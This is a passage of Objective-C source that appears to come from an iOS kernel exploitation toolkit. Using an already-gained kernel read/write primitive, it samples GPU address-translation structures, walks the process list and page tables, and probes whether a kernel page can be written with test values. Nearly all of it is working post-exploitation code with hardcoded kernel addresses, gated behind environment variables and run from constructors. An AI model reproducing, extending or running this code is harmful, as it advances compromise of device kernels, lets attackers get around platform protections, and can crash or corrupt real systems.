            if (sess) krw_kread_bulk_session_end();
            krw_transport_quiesce(3000);
            PLog(@"UATL ALL DONE");
            UATLiveLine(@"UATL ALL DONE");
            if (g_uatLiveFd >= 0) close(g_uatLiveFd);
            exit(0);
        }
    });
}
__attribute__((constructor(145)))
static void UATLiveCtor(void){ UATLiveEntry(); }

// ================= UAT-LIVE2: fast 16B-window sampler (no retarget cost) =================
// v1 showed H layout matches static model (H+0 magic 0x4b1d000000000002, H+0x18 active_ctx=0xffff,
// H+0x638 powered_off=1, flush slots all 0), but a 0x680-byte read costs ~650ms (104 window retargets).
// v2 pins the sampler to ONE 16-byte bulk window per sub-run (~syscall latency per sample):
//   A: H+0x10 (dekker flags/turn/active_ctx)
//   B: H+0x638 (powered_off)
//   C: H+0x640 (b648 + neighbors)
//   D: our TTBAT ctx slot (d0/d1 validity)
// Launch with env UAT_LIVE2=1.
typedef struct {
    uint64_t addr;
    volatile int stop;
    volatile int stage;
    uint64_t samples;
    uint64_t changes;
    uint64_t distinct;
    uint64_t vals[32][2];
    uint64_t t0;
    uint64_t lastChangeSample;
    uint64_t maxSamples;
    useconds_t throttleUs;
} FastSampler;

static uint64_t FastNowUs(void)
{
    static mach_timebase_info_data_t tb;
    if (tb.denom == 0) mach_timebase_info(&tb);
    return (uint64_t)((double)mach_absolute_time() * tb.numer / tb.denom / 1000.0);
}

static void *FastSamplerThread(void *arg)
{
    FastSampler *s = (FastSampler *)arg;
    uint64_t prev[2] = {0, 0};
    if (krw_kreadbuf(s->addr, prev, 16) != 0) return NULL;
    s->vals[0][0] = prev[0]; s->vals[0][1] = prev[1]; s->distinct = 1;
    s->t0 = FastNowUs();
    int lastStage = -1;
    while (!__atomic_load_n(&s->stop, __ATOMIC_RELAXED) && s->samples < s->maxSamples) {
        int stg = __atomic_load_n(&s->stage, __ATOMIC_RELAXED);
        if (stg != lastStage) {
            lastStage = stg;
            UATLiveLine(@"FSMP STAGE=%d sample=%llu addr=%#llx v0=%016llx v1=%016llx t_us=%llu",
                        stg, (unsigned long long)s->samples, s->addr, prev[0], prev[1],
                        (unsigned long long)(FastNowUs() - s->t0));
        }
        uint64_t cur[2] = {0, 0};
        if (krw_kreadbuf(s->addr, cur, 16) != 0) { usleep(200); continue; }
        s->samples++;
        if (cur[0] != prev[0] || cur[1] != prev[1]) {
            s->changes++;
            s->lastChangeSample = s->samples;
            UATLiveLine(@"FSMP CHG addr=%#llx sample=%llu t_us=%llu v0 %016llx -> %016llx v1 %016llx -> %016llx",
                        s->addr, (unsigned long long)s->samples,
                        (unsigned long long)(FastNowUs() - s->t0),
                        prev[0], cur[0], prev[1], cur[1]);
            // track distinct
            int found = 0;
            for (uint64_t i = 0; i < s->distinct && i < 32; ++i) {
                if (s->vals[i][0] == cur[0] && s->vals[i][1] == cur[1]) { found = 1; break; }
            }
            if (!found && s->distinct < 32) {
                s->vals[s->distinct][0] = cur[0];
                s->vals[s->distinct][1] = cur[1];
                s->distinct++;
            }
            prev[0] = cur[0]; prev[1] = cur[1];
        }
        if (s->throttleUs) usleep(s->throttleUs);
    }
    return NULL;
}

static void UATLive2RunOne(const char *tag, uint64_t addr, double workSeconds,
                           uint64_t maxSamples, useconds_t throttleUs,
                           id<MTLCommandQueue> q0, id<MTLCommandQueue> q1,
                           id<MTLCommandQueue> q2, id<MTLCommandQueue> q3,
                           id<MTLComputePipelineState> pso,
                           id<MTLBuffer> b0, id<MTLBuffer> b1, id<MTLBuffer> b2, id<MTLBuffer> b3)
{
    id<MTLCommandQueue> qs[4] = {q0, q1, q2, q3};
    id<MTLBuffer> bufs[4] = {b0, b1, b2, b3};
    FastSampler s; memset(&s, 0, sizeof s);
    s.addr = addr;
    s.stage = 1;
    s.maxSamples = maxSamples;
    s.throttleUs = throttleUs;
    pthread_t th;
    pthread_create(&th, NULL, FastSamplerThread, &s);
    usleep(150000);
    __atomic_store_n(&s.stage, 2, __ATOMIC_RELAXED);
    uint64_t end = FastNowUs() + (uint64_t)(workSeconds * 1e6);
    int rounds = 0;
    while (FastNowUs() < end) {
        id<MTLCommandBuffer> cbs[4];
        for (int i = 0; i < 4; ++i) {
            cbs[i] = [qs[i] commandBuffer];
            id<MTLComputeCommandEncoder> e = [cbs[i] computeCommandEncoder];
            [e setComputePipelineState:pso];
            [e setBuffer:bufs[i] offset:0 atIndex:0];
            [e dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
            [e endEncoding];
            [cbs[i] commit];
        }
        for (int i = 0; i < 4; ++i) [cbs[i] waitUntilCompleted];
        ++rounds;
    }
    __atomic_store_n(&s.stage, 3, __ATOMIC_RELAXED);
    usleep(120000);
    __atomic_store_n(&s.stop, 1, __ATOMIC_RELAXED);
    pthread_join(th, NULL);
    uint64_t durUs = FastNowUs() - s.t0;
    double rate = durUs ? (double)s.samples * 1e6 / (double)durUs : 0.0;
    PLog(@"UATL2 %s addr=%#llx samples=%llu changes=%llu distinct=%llu rounds=%d dur_us=%llu rate=%.0f/s",
         tag, addr, (unsigned long long)s.samples, (unsigned long long)s.changes,
         (unsigned long long)s.distinct, rounds, (unsigned long long)durUs, rate);
    UATLiveLine(@"UATL2 %s addr=%#llx samples=%llu changes=%llu distinct=%llu rounds=%d dur_us=%llu rate=%.0f/s",
                tag, addr, (unsigned long long)s.samples, (unsigned long long)s.changes,
                (unsigned long long)s.distinct, rounds, (unsigned long long)durUs, rate);
    for (uint64_t i = 0; i < s.distinct && i < 32; ++i)
        UATLiveLine(@"UATL2 %s distinct[%llu] v0=%016llx v1=%016llx", tag,
                    (unsigned long long)i, s.vals[i][0], s.vals[i][1]);
}

static void UATLive2Entry(void)
{
    if (getenv("UAT_LIVE2") == NULL) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"UATL2 begin pid=%d uid=%d", getpid(), getuid());
            UATLiveLine(@"UATL2 begin pid=%d", getpid());
            EnsureKernelcache();
            if (!EnsureKRW()) { PLog(@"UATL2 EnsureKRW fail"); UATLiveLine(@"UATL2 EnsureKRW fail"); exit(2); }
            uint64_t slide = krw_info().kernelSlide;
            BOOL sess = (krw_kread_bulk_session_begin() == 0);
            uint64_t g[4] = {0,0,0,0};
            for (int i = 0; i < 4; ++i)
                krw_kreadbuf(0xfffffe000b80ec38ULL + (uint64_t)i * 8 + slide, &g[i], 8);
            uint64_t TTBAT = g[2], H = g[3];
            PLog(@"UATL2 KRW ready slide=%#llx sess=%d TTBAT=%#llx H=%#llx", slide, sess, TTBAT, H);
            UATLiveLine(@"UATL2 KRW ready slide=%#llx sess=%d TTBAT=%#llx H=%#llx", slide, sess, TTBAT, H);

            // baseline TTBAT (64 windows ~0.4s)
            uint64_t base[128]; memset(base, 0, sizeof base);
            krw_kreadbuf(TTBAT, base, sizeof base);
            int baseValid = 0;
            for (int c = 0; c < 64; ++c) if (base[c*2] & 1) {
                baseValid++;
                UATLiveLine(@"UATL2 baseValid ctx[%02d] d0=%016llx d1=%016llx", c, base[c*2], base[c*2+1]);
            }
            PLog(@"UATL2 TTBAT baseline valid=%d", baseValid);
            UATLiveLine(@"UATL2 TTBAT baseline valid=%d", baseValid);

            // Metal setup before sampling
            id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
            id<MTLCommandQueue> qs[4];
            for (int i = 0; i < 4; ++i) qs[i] = [dev newCommandQueue];
            NSError *err = nil;
            NSString *src = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void spin(device uint* o[[buffer(0)]], uint g[[thread_position_in_grid]]){\n"
              "  uint a=0; for(uint i=0;i<300000;++i){a+=i*g;} o[g]=a; }\n";
            id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
            id<MTLComputePipelineState> pso = [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"spin"] error:&err];
            id<MTLBuffer> bufs[4];
            for (int i = 0; i < 4; ++i)
                bufs[i] = [dev newBufferWithLength:4096 options:MTLResourceStorageModeShared];
            PLog(@"UATL2 metal ready dev=%@ pso=%d", dev.name, pso != nil);

            // Sub-run A: H+0x10 flags/turn/active_ctx
            UATLive2RunOne("A_H10", H + 0x10, 1.5, 60000, 0, qs[0], qs[1], qs[2], qs[3], pso,
                           bufs[0], bufs[1], bufs[2], bufs[3]);
            // Sub-run B: H+0x630 (16B aligned; byte +8 = powered_off @0x638)
            UATLive2RunOne("B_H630", H + 0x630, 1.5, 60000, 10, qs[0], qs[1], qs[2], qs[3], pso,
                           bufs[0], bufs[1], bufs[2], bufs[3]);
            // Sub-run C: H+0x640 b648 + neighbors
            UATLive2RunOne("C_H640", H + 0x640, 1.0, 40000, 10, qs[0], qs[1], qs[2], qs[3], pso,
                           bufs[0], bufs[1], bufs[2], bufs[3]);
            // Sub-run E: H+0x000 magic + micro_magic mirror
            UATLive2RunOne("E_H0", H + 0x0, 1.0, 60000, 10, qs[0], qs[1], qs[2], qs[3], pso,
                           bufs[0], bufs[1], bufs[2], bufs[3]);

            // Find our TTBAT ctx slot (newly valid vs baseline)
            uint64_t now[128]; memset(now, 0, sizeof now);
            krw_kreadbuf(TTBAT, now, sizeof now);
            int ourCtx = -1;
            for (int c = 0; c < 64; ++c) {
                int wasValid = (base[c*2] & 1) != 0;
                int isValid = (now[c*2] & 1) != 0;
                if (isValid) UATLiveLine(@"UATL2 afterLoadValid ctx[%02d] d0=%016llx d1=%016llx", c, now[c*2], now[c*2+1]);
                if (wasValid != isValid) {
                    if (ourCtx < 0) ourCtx = c;
                    UATLiveLine(@"UATL2 ctx[%02d] valid %d -> %d", c, wasValid, isValid);
                }
            }
            PLog(@"UATL2 ourCtx=%d", ourCtx);
            UATLiveLine(@"UATL2 ourCtx=%d", ourCtx);
            if (ourCtx >= 0) {
                UATLive2RunOne("D_TTBAT", TTBAT + (uint64_t)ourCtx * 16, 1.0, 20000, 0,
                               qs[0], qs[1], qs[2], qs[3], pso,
                               bufs[0], bufs[1], bufs[2], bufs[3]);
            }

            // read H+0/H+8 again + powered_off after load
            uint64_t hm[2] = {0,0};
            krw_kreadbuf(H, hm, 16);
            uint8_t po = 0, b648 = 0;
            krw_kreadbuf(H + 1592, &po, 1);
            krw_kreadbuf(H + 1608, &b648, 1);
            PLog(@"UATL2 after-load H0=%#llx H8=%#llx powered_off=%u b648=%u", hm[0], hm[1], po, b648);
            UATLiveLine(@"UATL2 after-load H0=%#llx H8=%#llx powered_off=%u b648=%u", hm[0], hm[1], po, b648);

            // teardown
            for (int i = 0; i < 4; ++i) bufs[i] = nil;
            pso = nil; lib = nil;
            for (int i = 0; i < 4; ++i) qs[i] = nil;
            dev = nil;
            usleep(300000);

            uint64_t post[128]; memset(post, 0, sizeof post);
            krw_kreadbuf(TTBAT, post, sizeof post);
            int pv = 0; for (int c = 0; c < 64; ++c) if (post[c*2] & 1) pv++;
            for (int c = 0; c < 64; ++c) if (post[c*2] & 1)
                UATLiveLine(@"UATL2 postValid ctx[%02d] d0=%016llx d1=%016llx", c, post[c*2], post[c*2+1]);
            PLog(@"UATL2 post-teardown TTBAT valid=%d", pv);
            UATLiveLine(@"UATL2 post-teardown TTBAT valid=%d", pv);
            if (sess) krw_kread_bulk_session_end();
            krw_transport_quiesce(3000);
            PLog(@"UATL2 ALL DONE");
            UATLiveLine(@"UATL2 ALL DONE");
            if (g_uatLiveFd >= 0) close(g_uatLiveFd);
            exit(0);
        }
    });
}
__attribute__((constructor(146)))
static void UATLive2Ctor(void){ UATLive2Entry(); }

// ================= TTBAT_WTEST (run628): is TTBAT page RO (type=20-like) or writable? =================
// Env: TTBAT_WTEST=1
// Safe design: test on an UNUSED TTBAT slot (d0=d1=0) first with bit0=0 test pattern
// (valid bit stays 0 -> GPU never treats slot as valid; kwrite64_exact on a 0 slot is non-destructive).
// Every step is flushed to Documents/ttbat_wtest.log (F_FULLFSYNC) before executing, so a kernel
// panic leaves exact pre-write record + .ips (ESR/FAR/pc).
static int g_ttFd = -1;
static void TTLog(NSString *fmt, ...)
{
    va_list ap; va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    PLog(@"TTW %@", line);
    if (g_ttFd < 0) {
        NSString *p = DocumentsPath(@"ttbat_wtest.log");
        g_ttFd = open(p.fileSystemRepresentation, O_WRONLY | O_CREAT | O_APPEND, 0644);
    }
    if (g_ttFd >= 0) {
        NSData *d = [[line stringByAppendingString:@"\n"] dataUsingEncoding:NSUTF8StringEncoding];
        if (d.length) { (void)write(g_ttFd, d.bytes, d.length); fcntl(g_ttFd, F_FULLFSYNC); }
    }
}

static void TTDumpFteAndPte(uint64_t labelVA, uint64_t rootVA, uint64_t delta, uint64_t va)
{
    // walk rootVA (3-level, 16KB granule, same indices as SBXWalkKva)
    const uint64_t mask = 0x0000ffffffffc000ULL;
    uint64_t tva = rootVA, pte = 0, e = 0;
    int ok = 0, apOut = -1;
    for (int lvl = 0; lvl < 3; ++lvl) {
        uint64_t idx = (va >> (lvl==0?36:(lvl==1?25:14))) & 0x7ffULL;
        e = 0;
        if (krw_kreadbuf(tva + idx*8, &e, 8) != 0) { TTLog(@"WALK %s lvl%d READ_FAIL @%#llx", labelVA, lvl, tva+idx*8); break; }
        TTLog(@"WALK %s lvl%d idx=%llu tte=%#llx @%#llx", labelVA, lvl, (unsigned long long)idx, e, tva+idx*8);
        if ((e & 3) != 3) break;
        if (lvl < 2) tva = (e & mask) + delta;
        else { pte = e; apOut = (int)((e >> 6) & 3); ok = 1; }
    }
    if (ok) TTLog(@"PTE %s va=%#llx pte=%#llx AP[2:1]=%d (0=EL1_RW,2=EL1_RO) attrIndx=%llu PA=%#llx",
                  labelVA, va, pte, apOut, (unsigned long long)((pte>>2)&7), pte & mask);
}

static void TTWriteTestOne(const char *tag, uint64_t addr, uint64_t orig, uint64_t testVal)
{
    uint64_t rb = 0;
    TTLog(@"--- %s target addr=%#llx orig=%#llx testVal=%#llx ---", tag, addr, orig, testVal);
    // 1) kmax64 (single atomic max store, no transient zero)
    TTLog(@"PRE-WRITE kmax64 addr=%#llx val=%#llx", addr, testVal);
    int rc1 = krw_kmax64(addr, testVal);
    int okR1 = KRead(addr, &rb, 8) ? 1 : 0;
    TTLog(@"POST-WRITE kmax64 rc=%d readOk=%d readback=%#llx changed=%d err=%@",
          rc1, okR1, rb, (okR1 && rb != orig) ? 1 : 0, rc1 ? krw_last_error() : @"-");
    if (okR1 && rb != orig) {
        TTLog(@"WRITE-SUCCEEDED kmax64 %s -> restoring via kzero64", tag);
        TTLog(@"PRE-WRITE restore kzero64 addr=%#llx", addr);
        int rcr = krw_kzero64(addr);
        uint64_t rb2 = 0; KRead(addr, &rb2, 8);
        TTLog(@"POST-RESTORE kzero64 rc=%d readback=%#llx (expect %#llx)", rcr, rb2, orig);
    }
    // 2) kwrite64_exact (zero + max)
    uint64_t rb3 = 0; KRead(addr, &rb3, 8);
    TTLog(@"PRE-WRITE kwrite64_exact addr=%#llx val=%#llx (pre-read=%#llx)", addr, testVal, rb3);
    int rc2 = krw_kwrite64_exact(addr, testVal);
    uint64_t rb4 = 0; int okR2 = KRead(addr, &rb4, 8) ? 1 : 0;
    TTLog(@"POST-WRITE kwrite64_exact rc=%d readOk=%d readback=%#llx changed=%d err=%@",
          rc2, okR2, rb4, (okR2 && rb4 != rb3) ? 1 : 0, rc2 ? krw_last_error() : @"-");
    if (okR2 && rb4 != orig) {
        TTLog(@"WRITE-SUCCEEDED kwrite64_exact %s -> restoring via kzero64", tag);
        int rcr = krw_kzero64(addr);
        uint64_t rb5 = 0; KRead(addr, &rb5, 8);
        TTLog(@"POST-RESTORE kzero64 rc=%d readback=%#llx (expect %#llx)", rcr, rb5, orig);
    }
}

static void TTBatWTestEntry(void)
{
    if (getenv("TTBAT_WTEST") == NULL) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            TTLog(@"=== TTBAT_WTEST begin pid=%d uid=%d ===", getpid(), getuid());
            EnsureKernelcache();
            if (!EnsureKRW()) { TTLog(@"EnsureKRW fail"); exit(2); }
            uint64_t slide = krw_info().kernelSlide;
            BOOL sess = (krw_kread_bulk_session_begin() == 0);
            KRWProcessLayout layout = {0};
            krw_process_layout(&layout);

            // find self proc -> task -> map -> pmap -> rootVA/rootPA -> delta
            uint64_t head = 0, selfProc = 0;
            KReadPtr(layout.allproc + slide, &head);
            uint64_t cur = Strip(head);
            for (int i = 0; IsKernelPointer(cur) && i < 2000; ++i) {
                int32_t pid = -1;
                KRead(cur + layout.procPidOffset, &pid, 4);
                if (pid == getpid()) { selfProc = cur; break; }
                uint64_t nxt = 0; KReadPtr(cur, &nxt); cur = Strip(nxt);
            }
            uint64_t ro=0, task=0, map=0, pmap=0, rootVA=0, rootPA=0;
            KReadPtr(selfProc + layout.procROOffset, &ro);
            KReadPtr(ro + 0x8, &task);
            KReadPtr(task + 0x28, &map);
            KReadPtr(map + 0x58, &pmap);
            KRead(pmap, &rootVA, 8); KRead(pmap + 8, &rootPA, 8);
            uint64_t delta = rootVA - rootPA;
            TTLog(@"PMAP selfProc=%#llx pmap=%#llx rootVA=%#llx rootPA=%#llx delta=%#llx",
                  selfProc, pmap, rootVA, rootPA, delta);

            uint64_t TTBAT = 0;
            KRead(0xfffffe000b80ec48ULL + slide, &TTBAT, 8);
            uint64_t H = 0;
            KRead(0xfffffe000b80ec50ULL + slide, &H, 8);
            TTLog(@"ADDR TTBAT=%#llx H=%#llx slide=%#llx sess=%d", TTBAT, H, slide, sess);

            // phystokv segment table for alternative KV alias
            BOOL segOk = SBXInitPhysSegments(slide);
            uint64_t paLinear = TTBAT - delta;
            uint64_t segKV = segOk ? SBXPAToKV(paLinear) : 0;
            TTLog(@"PHYS TTBAT-delta PA=%#llx segKV=%#llx segOk=%d (segKV+paOffset diff from TTBAT? diff=%#llx)",
                  paLinear, segKV, segOk, segKV ? (segKV - TTBAT) : 0);

            // FTE for TTBAT page
            uint64_t ttPaPage = paLinear & ~0x3fffULL;
            uint64_t fteAddr = 0xfffffdf000000000ULL + ((ttPaPage >> 14) - 0x4001293ULL) * 16ULL;
            uint64_t fw[2] = {0,0};
            KRead(fteAddr, fw, 16);
            TTLog(@"FTE TTBAT PA=%#llx fteAddr=%#llx w0=%016llx w1=%016llx type=%u rd=%#x wx=%#x",
                  ttPaPage, fteAddr, fw[0], fw[1], (unsigned)((fw[0]>>16)&0xff),
                  (unsigned)(fw[1]&0xffffffffULL), (unsigned)((fw[1]>>32)&0xffffffffULL));

            TTDumpFteAndPte("TTBAT_native", rootVA, delta, TTBAT);
            if (segKV && segKV != TTBAT) TTDumpFteAndPte("TTBAT_segKV", rootVA, delta, segKV);

            // read TTBAT slots to find unused (both qwords == 0) and count valid
            uint64_t tb[128]; memset(tb, 0, sizeof tb);
            krw_kreadbuf(TTBAT, tb, sizeof tb);
            int validCnt = 0, unusedCtx = -1;
            for (int c = 0; c < 64; ++c) {
                if (tb[c*2] & 1) validCnt++;
                if (tb[c*2] == 0 && tb[c*2+1] == 0 && unusedCtx < 0 && c >= 16) unusedCtx = c;
            }
            TTLog(@"TTBAT baseline valid=%d chosen unused slot=%d", validCnt, unusedCtx);
            if (unusedCtx < 0) { TTLog(@"no unused slot found, abort"); exit(3); }

            // Test A: native TTBAT unused slot d0 (bit0 stays 0 in testVal)
            uint64_t slotAddr = TTBAT + (uint64_t)unusedCtx * 16;
            uint64_t testVal = 0x00000000DEAD0000ULL; // bit0 = 0 -> never valid
            TTWriteTestOne("A_native_d0_kmax_then_exact", slotAddr, 0, testVal);

            // Test B: d1 of same unused slot
            uint64_t slotAddr1 = slotAddr + 8;
            TTWriteTestOne("B_native_d1_kmax_then_exact", slotAddr1, 0, testVal);

            // Test C: alternative phystokv segment alias of same TTBAT page (if distinct VA)
            if (segKV && segKV != TTBAT) {
                uint64_t segSlot = segKV + (uint64_t)unusedCtx * 16;
                TTWriteTestOne("C_segKV_d0_kmax_then_exact", segSlot, 0, testVal);
            } else {
                TTLog(@"SKIP C_segKV (same VA or segKV=0)");
            }

            // Final verify all unused slots still zero & all baseline valid slots unchanged
            uint64_t post[128]; memset(post, 0, sizeof post);
            krw_kreadbuf(TTBAT, post, sizeof post);
            int diffs = 0;
            for (int i = 0; i < 128; ++i) if (post[i] != tb[i]) diffs++;
            TTLog(@"FINAL TTBAT diff qwords vs baseline=%d", diffs);
            if (sess) krw_kread_bulk_session_end();
            krw_transport_quiesce(3000);
            TTLog(@"ALL DONE");
            if (g_ttFd >= 0) close(g_ttFd);
            exit(0);
        }
    });
}
__attribute__((constructor(147)))
static void TTBatWTestCtor(void){ TTBatWTestEntry(); }
